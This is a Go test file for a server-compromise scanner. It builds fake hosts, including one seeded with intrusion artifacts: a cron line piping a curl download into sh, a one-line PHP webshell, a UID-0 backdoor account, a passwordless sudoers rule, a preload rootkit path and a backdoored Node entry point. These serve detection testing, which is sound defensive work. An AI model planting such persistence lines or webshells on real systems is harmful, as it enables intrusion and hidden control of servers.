package hostsec

import (
	"errors"
	"io/fs"
	"os"
	"os/exec"
	"path/filepath"
	"strconv"
	"strings"
	"testing"
	"time"
)

const (
	opKey    = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl operator@laptop"
	evilKey  = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIBRjYmQ6Zm9vYmFyYmF6cXV4cXV1eHh4eHh4eHh4eHh4eHh4 backdoor"
	passwdOK = "root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\nnextdeploy:x:999:999::/opt/nextdeploy:/usr/sbin/nologin\n" // #nosec G101 -- /etc/passwd fixture, no secrets
)

type fakeBox struct {
	t    *testing.T
	root string
	cmds map[string]string // "name args" prefix -> output.
	fail map[string]bool
}

// unitFileLine is one `systemctl list-unit-files` row: UNIT STATE PRESET.
func unitFileLine(unit string) string {
	const state = "enabled"

	return unit + " " + state + " " + state + "\n"
}

func newBox(t *testing.T) *fakeBox {
	t.Helper()

	box := &fakeBox{t: t, root: t.TempDir(), cmds: map[string]string{}, fail: map[string]bool{}}
	box.write("/etc/hostname", "web-1\n")
	box.write("/etc/passwd", passwdOK)
	box.write("/root/.ssh/authorized_keys", opKey+"\n")
	box.write("/etc/sudoers", "root ALL=(ALL:ALL) ALL\n")
	box.write("/etc/cron.d/nextdeploy-geoip", "17 4 4 * * root nextdeployd geoip update\n")
	box.write("/proc/uptime", "100000.00 1.00\n")
	box.cmds["sshd -T"] = "port 22\npasswordauthentication no\npermitrootlogin without-password\n"
	box.cmds["ufw status"] = "Status: active\n"
	box.cmds["ss -H -tulpn"] = strings.Join([]string{
		`tcp   LISTEN 0 4096 0.0.0.0:22      0.0.0.0:* users:(("sshd",pid=800,fd=3))`,
		`tcp   LISTEN 0 4096 *:443           *:*       users:(("caddy",pid=900,fd=7))`,
		`tcp   LISTEN 0 511  *:3000          *:*       users:(("node",pid=1200,fd=20))`,
		`tcp   LISTEN 0 4096 127.0.0.1:2019  0.0.0.0:* users:(("caddy",pid=900,fd=3))`,
		`udp   UNCONN 0 0    127.0.0.53%lo:53 0.0.0.0:* users:(("systemd-resolve",pid=500,fd=13))`,
	}, "\n")
	box.cmds["systemctl list-unit-files"] = unitFileLine("ssh.service") + unitFileLine("caddy.service") +
		unitFileLine("nextdeploy-web-1700000000-abc.service")
	box.cmds["systemctl is-active --quiet fail2ban"] = ""
	box.cmds["fail2ban-client status"] = "Status\n|- Number of jail: 1\n`- Jail list: caddy\n"
	box.cmds["fail2ban-client status caddy"] = "`- Actions\n   |- Currently banned: 3\n"
	box.cmds["journalctl"] = "2026-12-01T10:00:00+0000 web-1 sshd[1]: Accepted publickey for root from 81.2.69.142 port 5000 ssh2: ED25519 SHA256:x\n"
	box.write("/etc/apt/apt.conf.d/20auto-upgrades", `APT::Periodic::Unattended-Upgrade "1";`)
	box.process(800, "sshd", "/usr/sbin/sshd", 0)
	box.process(1200, "node", "/usr/bin/node", 95) // busy app: known, not flagged.
	box.release("web", "1700000000-abc", map[string]string{
		"server.js":                        "require('next')",
		".next/server/app/page.js":         "export default 1",
		".next/server/app/index.html":      "<html>v1</html>",
		"public/logo.svg":                  "<svg/>",
		"node_modules/next/dist/server.js": "module.exports={}",
		".env.nextdeploy":                  "SECRET=1",
	})

	return box
}

func (b *fakeBox) write(p, content string) {
	b.writeHost(filepath.Join(b.root, p), content)
}

// writeHost writes a file at a real (already root-prefixed) path.
func (b *fakeBox) writeHost(full, content string) {
	b.t.Helper()

	err := os.MkdirAll(filepath.Dir(full), 0o750)
	if err != nil {
		b.t.Fatal(err)
	}

	err = os.WriteFile(full, []byte(content), 0o600)
	if err != nil {
		b.t.Fatal(err)
	}
}

func (b *fakeBox) process(pid int, comm, exe string, cpuPct float64) {
	b.t.Helper()

	dir := filepath.Join(b.root, "proc", itoa(pid))
	b.writeHost(filepath.Join(dir, "comm"), comm+"\n")

	err := os.Symlink(exe, filepath.Join(dir, "exe"))
	if err != nil {
		b.t.Fatal(err)
	}

	// started at uptime 10000s (100Hz ticks); ran cpuPct of the 90000s since.
	ticks := int(cpuPct / 100 * 90000 * 100)
	stat := "1 (" + comm + ") S" + strings.Repeat(" 0", 10) + " " + itoa(ticks) + " 0" + strings.Repeat(" 0", 6) + " 1000000 0 0"
	b.writeHost(filepath.Join(dir, "stat"), stat)
}

func itoa(n int) string { return strconv.Itoa(n) }

func (b *fakeBox) release(app, releaseID string, files map[string]string) {
	b.t.Helper()

	rel := filepath.Join(DefaultAppsDir, app, "releases", releaseID)
	for p, c := range files {
		b.write(filepath.Join(rel, p), c)
	}

	cur := filepath.Join(b.root, DefaultAppsDir, app, "current")

	err := os.Remove(cur)
	if err != nil && !errors.Is(err, fs.ErrNotExist) {
		b.t.Fatal(err)
	}

	err = os.Symlink(filepath.Join(b.root, rel), cur)
	if err != nil {
		b.t.Fatal(err)
	}

	err = WriteReleaseManifest(filepath.Join(b.root, DefaultIntegrityDir), filepath.Join(b.root, DefaultAppsDir),
		app, releaseID, filepath.Join(b.root, rel))
	if err != nil {
		b.t.Fatal(err)
	}
}

func (b *fakeBox) sys() System {
	return System{
		Root: b.root,
		Run: func(name string, args ...string) (string, error) {
			full := strings.TrimSpace(name + " " + strings.Join(args, " "))

			best := ""
			for k := range b.cmds {
				if strings.HasPrefix(full, k) && len(k) > len(best) {
					best = k
				}
			}

			if best == "" || b.fail[best] {
				return "", os.ErrNotExist
			}

			return b.cmds[best], nil
		},
		Country: func(ip string) string {
			if ip == "81.2.69.142" {
				return "GB"
			}

			return ""
		},
		Now: func() time.Time { return time.Date(2026, 12, 2, 12, 0, 0, 0, time.UTC) },
	}
}

func (b *fakeBox) check(base *Baseline) *Report {
	opts := Options{
		Baseline:     Baseline{CreatedAt: time.Time{}, Users: nil, SSHKeys: nil, Files: nil, Services: nil, Listeners: nil},
		HasBaseline:  false,
		IntegrityDir: DefaultIntegrityDir, AppsDir: DefaultAppsDir, LoginWindow: 0,
	}
	if base != nil {
		opts.Baseline, opts.HasBaseline = *base, true
	}
	// integrity paths are host paths; checkIntegrity prefixes Root itself.
	return Run(b.sys(), &opts)
}

func findings(r *Report, sev Severity, check string) []Finding {
	var out []Finding

	for i := range r.Findings {
		if r.Findings[i].Severity == sev && (check == "" || r.Findings[i].Check == check) {
			out = append(out, r.Findings[i])
		}
	}

	return out
}

func TestCleanHardenedServer(t *testing.T) {
	box := newBox(t)
	base := CollectBaseline(box.sys())

	rep := box.check(&base)
	if rep.Counts[Critical]+rep.Counts[High] != 0 {
		var buf strings.Builder
		Format(&buf, rep, FormatOptions{Verbose: false})
		t.Fatalf("clean server flagged:\n%s", buf.String())
	}

	if rep.Verdict != "no-signs-found" || rep.ExitCode() != 0 {
		t.Errorf("verdict=%s exit=%d", rep.Verdict, rep.ExitCode())
	}

	if len(findings(rep, OK, "integrity")) != 1 {
		t.Errorf("release integrity should pass: %+v", rep.Findings)
	}
}

func TestCompromisedServer(t *testing.T) {
	box := newBox(t)
	base := CollectBaseline(box.sys())

	// What an intruder typically leaves behind:.
	box.write("/etc/passwd", passwdOK+"sysadm:x:0:0::/root:/bin/bash\n")            // UID-0 backdoor account.
	box.write("/root/.ssh/authorized_keys", opKey+"\n"+evilKey+"\n")                // persistence key.
	box.write("/etc/cron.d/.update", "* * * * * root curl -s http://x/y.sh | sh\n") // cron persistence.
	box.write("/etc/ld.so.preload", "/usr/lib/libprocesshider.so\n")                // rootkit hook.
	box.write("/etc/sudoers.d/90-sysadm", "sysadm ALL=(ALL) NOPASSWD:ALL\n")        // sudo backdoor.
	box.cmds["systemctl list-unit-files"] += unitFileLine("kworkerd.service")       // boot persistence.
	box.cmds["ss -H -tulpn"] += "\n" + `tcp LISTEN 0 128 0.0.0.0:4444 0.0.0.0:* users:(("kworkerd",pid=6666,fd=3))`
	box.process(6666, "kworkerd", "/tmp/.x/kworkerd", 0)   // payload in /tmp.
	box.process(7777, "xmrig", "/usr/local/bin/xmrig", 99) // miner.

	var journal strings.Builder
	for range 30 {
		journal.WriteString("2026-12-01T09:00:00+0000 web-1 sshd[2]: Failed password for root from 45.9.20.1 port 1 ssh2\n")
	}

	journal.WriteString("2026-12-01T09:05:00+0000 web-1 sshd[3]: Accepted password for root from 45.9.20.1 port 2 ssh2\n")
	box.cmds["journalctl"] += journal.String()
	rel := filepath.Join(DefaultAppsDir, "web", "releases", "1700000000-abc")
	box.write(filepath.Join(rel, "server.js"), "require('next');require('child_process').exec(process.env.X)") // backdoored app.
	box.write(filepath.Join(rel, "public", "shell.php"), "<?php system($_GET['c']);")                          // webshell.
	box.write(filepath.Join(rel, ".next", "server", "app", "index.html"), "<html>v2 via ISR</html>")           // legit ISR write.

	rep := box.check(&base)

	want := map[string]Severity{
		"accounts": Critical, "processes": Critical, "logins": Critical, "integrity": Critical,
		"ssh-keys": High, "cron": High, "services": High, "sudoers": High, "listeners": Medium,
	}
	for check, sev := range want {
		if len(findings(rep, sev, check)) == 0 {
			var buf strings.Builder
			Format(&buf, rep, FormatOptions{Verbose: false})
			t.Errorf("expected a %s %s finding:\n%s", sev, check, buf.String())
		}
	}

	if d := strings.Join(findings(rep, High, "sudoers")[0].Detail, ","); d != "/etc/sudoers.d/90-sysadm (new)" {
		t.Errorf("sudoers detail = %s", d)
	}

	integ := findings(rep, Critical, "integrity")[0]

	joined := strings.Join(integ.Detail, "\n")
	if !strings.Contains(joined, "modified: server.js") || !strings.Contains(joined, "added:    public/shell.php") {
		t.Errorf("integrity detail = %v", integ.Detail)
	}

	if strings.Contains(joined, "index.html") {
		t.Errorf("ISR output must not count as tampering: %v", integ.Detail)
	}

	procs := strings.Join(findings(rep, Critical, "processes")[0].Detail, "\n") + strings.Join(findings(rep, Critical, "processes")[1].Detail, "\n")
	if !strings.Contains(procs, "xmrig") || !strings.Contains(procs, "/tmp/.x/kworkerd") {
		t.Errorf("process findings = %s", procs)
	}

	if rep.Verdict != "possible-compromise" || rep.ExitCode() != 3 {
		t.Errorf("verdict=%s exit=%d", rep.Verdict, rep.ExitCode())
	}
}

func TestWeakPostureWithoutBaseline(t *testing.T) {
	box := newBox(t)
	box.cmds["sshd -T"] = "port 22\npasswordauthentication yes\npermitrootlogin yes\n"
	box.fail["ufw status"] = true
	delete(box.cmds, "systemctl is-active --quiet fail2ban")
	box.write("/etc/apt/apt.conf.d/20auto-upgrades", "")

	rep := box.check(nil)
	if len(findings(rep, High, "ssh")) != 2 || len(findings(rep, High, "firewall")) != 1 {
		t.Errorf("ssh/firewall findings wrong: %+v", rep.Findings)
	}
	// No firewall: the publicly bound Node port is a real exposure.
	if len(findings(rep, High, "listeners")) != 1 {
		t.Errorf("exposed node port should be high without a firewall: %+v", findings(rep, "", "listeners"))
	}

	if len(findings(rep, Medium, "updates")) != 1 || len(findings(rep, Medium, "fail2ban")) != 1 {
		t.Error("updates/fail2ban findings missing")
	}

	if rep.Verdict != "at-risk" || rep.ExitCode() != 2 {
		t.Errorf("verdict=%s exit=%d", rep.Verdict, rep.ExitCode())
	}
}

func TestUnknownCPUHogIsFlaggedButBusyAppIsNot(t *testing.T) {
	box := newBox(t)
	box.process(4242, "systemd-helper", "/usr/lib/systemd-helper", 97)
	rep := box.check(nil)

	hogs := findings(rep, Medium, "processes")
	if len(hogs) != 1 || !strings.Contains(strings.Join(hogs[0].Detail, ""), "systemd-helper") {
		t.Fatalf("hog findings = %+v", hogs)
	}

	if strings.Contains(strings.Join(hogs[0].Detail, ""), "node") {
		t.Error("the app's own node process must not be flagged as a hog")
	}
}

func TestLoginsAnnotatedWithCountry(t *testing.T) {
	box := newBox(t)
	rep := box.check(nil)

	info := findings(rep, Info, "logins")
	if len(info) == 0 || !strings.Contains(info[0].Detail[0], "81.2.69.142 [GB] via publickey") {
		t.Errorf("logins = %+v", info)
	}
}

func TestKeyFingerprintMatchesSSHKeygen(t *testing.T) {
	bin, err := exec.LookPath("ssh-keygen")
	if err != nil {
		t.Skip("ssh-keygen not installed")
	}

	keyFile := filepath.Join(t.TempDir(), "k.pub")

	err = os.WriteFile(keyFile, []byte(opKey+"\n"), 0o600)
	if err != nil {
		t.Fatal(err)
	}

	out, err := exec.CommandContext(t.Context(), bin, "-lf", keyFile).Output() // #nosec G204 -- ssh-keygen from PATH on a temp fixture
	if err != nil {
		t.Skip("ssh-keygen could not parse the fixture key")
	}

	want := strings.Fields(string(out))[1]
	if got := keyFingerprint(opKey); !strings.HasPrefix(got, want+" ") {
		t.Errorf("fingerprint %q, ssh-keygen says %q", got, want)
	}

	if got := keyFingerprint(`command="/bin/true",no-pty ` + opKey); !strings.HasPrefix(got, want) {
		t.Errorf("options prefix not handled: %q", got)
	}
}

func TestBaselineRoundTrip(t *testing.T) {
	box := newBox(t)

	path := filepath.Join(t.TempDir(), "sec", "baseline.json")

	_, found, err := LoadBaseline(path)
	if found || err != nil {
		t.Fatalf("missing baseline: found=%v err=%v", found, err)
	}

	base := CollectBaseline(box.sys())

	err = SaveBaseline(path, &base)
	if err != nil {
		t.Fatal(err)
	}

	got, found, err := LoadBaseline(path)
	if err != nil || !found || len(got.SSHKeys["root"]) != 1 || len(got.Services) != 2 {
		t.Fatalf("round trip: %+v found=%v err=%v", got, found, err)
	}

	info, err := os.Stat(path)
	if err != nil {
		t.Fatal(err)
	}

	if info.Mode().Perm() != 0o600 {
		t.Errorf("baseline must be root-only, got %v", info.Mode().Perm())
	}
}

// A process name is chosen by whoever starts the process. A miner renamed
// "node" and run from the app's home directory used to pass as the app in the
// listener check and as a known-busy program in the CPU check.
func TestRenamedProcessIsNotTheApp(t *testing.T) {
	box := newBox(t)
	base := CollectBaseline(box.sys())

	box.cmds["ss -H -tulpn"] += "\n" + `tcp LISTEN 0 128 0.0.0.0:31337 0.0.0.0:* users:(("node",pid=6667,fd=3))`
	box.process(6667, "node", "/home/web/.local/node", 0)
	box.process(6668, "node", "/home/web/.cache/node", 95)

	rep := box.check(&base)

	listen := findings(rep, Medium, chkListeners) // Medium: the firewall may block it.
	if len(listen) == 0 || !strings.Contains(strings.Join(listen[0].Detail, ","), ":31337") {
		var buf strings.Builder
		Format(&buf, rep, FormatOptions{Verbose: false})
		t.Errorf("renamed listener not reported as unexpected:\n%s", buf.String())
	}

	hogs := findings(rep, Medium, chkProcesses)
	if len(hogs) == 0 || !strings.Contains(strings.Join(hogs[0].Detail, ","), "pid 6668") {
		var buf strings.Builder
		Format(&buf, rep, FormatOptions{Verbose: false})
		t.Errorf("renamed CPU hog not reported:\n%s", buf.String())
	}
}
